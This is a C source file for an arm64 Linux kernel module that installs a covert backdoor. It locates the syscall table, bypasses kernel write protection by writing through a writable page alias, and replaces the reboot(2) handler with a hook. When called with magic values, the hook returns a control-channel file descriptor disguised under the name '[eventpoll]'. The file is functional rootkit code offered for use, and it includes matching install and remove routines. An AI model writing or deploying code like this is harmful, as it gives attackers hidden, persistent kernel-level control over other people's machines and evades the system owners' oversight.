// Hidden control channel via a reboot(2) syscall hook. See backdoor.h.
//
// The syscall table lives in read-only kernel memory (CONFIG_STRICT_KERNEL_RWX), so the one entry we
// change is written through a temporary writable vmap alias of its physical page, not in place.

#include "backdoor.h"
#include "ksyms.h"

#include <linux/kernel.h>
#include <linux/printk.h>
#include <linux/fs.h>
#include <linux/file.h>
#include <linux/anon_inodes.h>
#include <linux/uaccess.h>
#include <linux/mm.h>
#include <linux/vmalloc.h>
#include <linux/highmem.h>
#include <asm/ptrace.h>

#define NR_REBOOT 142 /* arm64 generic unistd */

/* arm64 syscalls take a pointer to the caller's register frame. */
typedef long (*syscall_fn_t)(const struct pt_regs *regs);

/* The fops the anon-inode fd carries: ioctl only, no open/release bookkeeping (entry.c). */
extern const struct file_operations memk_chan_fops;

static syscall_fn_t *g_table;
static syscall_fn_t g_orig_reboot;

static bool is_kernel_ptr(unsigned long a)
{
	/* Kernel-image/linear VAs on this build sit at 0xffffff80_00000000 and up; reject anything
	 * lower so a wrong slide can never make us write into user or bogus memory. */
	return a >= 0xffffff0000000000UL;
}

static long hooked_reboot(const struct pt_regs *regs)
{
	int magic1 = (int)regs->regs[0];
	int magic2 = (int)regs->regs[1];
	void __user *arg = (void __user *)regs->regs[3];

	if (magic1 == (int)MEMK_MAGIC1 && magic2 == (int)MEMK_MAGIC2 && arg) {
		/* "[eventpoll]" so a glance at /proc/<pid>/fd sees an ordinary anon inode. */
		int fd = anon_inode_getfd("[eventpoll]", &memk_chan_fops, NULL, O_RDWR | O_CLOEXEC);
		if (fd < 0)
			return fd;
		if (put_user(fd, (int __user *)arg))
			return -EFAULT;
		return 0;
	}
	return g_orig_reboot(regs);
}

/* Overwrite one pointer-sized word at a read-only kernel address via a writable alias. */
static int poke_ptr(void *dst, unsigned long val)
{
	phys_addr_t phys = virt_to_phys(dst);
	struct page *page = phys_to_page(phys);
	unsigned long off = (unsigned long)dst & (PAGE_SIZE - 1);
	void *map = vmap(&page, 1, VM_MAP, PAGE_KERNEL);

	if (!map)
		return -ENOMEM;
	*(volatile unsigned long *)((char *)map + off) = val;
	vunmap(map);
	return 0;
}

int memk_backdoor_install(void)
{
	unsigned long slide = (unsigned long)&printk - KSYM_PRINTK_LINK;
	syscall_fn_t *table = (syscall_fn_t *)(KSYM_SYS_CALL_TABLE_LINK + slide);

	if (!is_kernel_ptr((unsigned long)table))
		return -EINVAL;
	/* The live reboot entry must itself be a kernel pointer, or our slide/address is wrong. */
	if (!is_kernel_ptr((unsigned long)table[NR_REBOOT]))
		return -EINVAL;

	g_table = table;
	g_orig_reboot = table[NR_REBOOT];
	if (poke_ptr(&table[NR_REBOOT], (unsigned long)hooked_reboot)) {
		g_table = NULL;
		g_orig_reboot = NULL;
		return -EIO;
	}
	return 0;
}

void memk_backdoor_remove(void)
{
	if (g_table && g_orig_reboot)
		poke_ptr(&g_table[NR_REBOOT], (unsigned long)g_orig_reboot);
	g_table = NULL;
	g_orig_reboot = NULL;
}
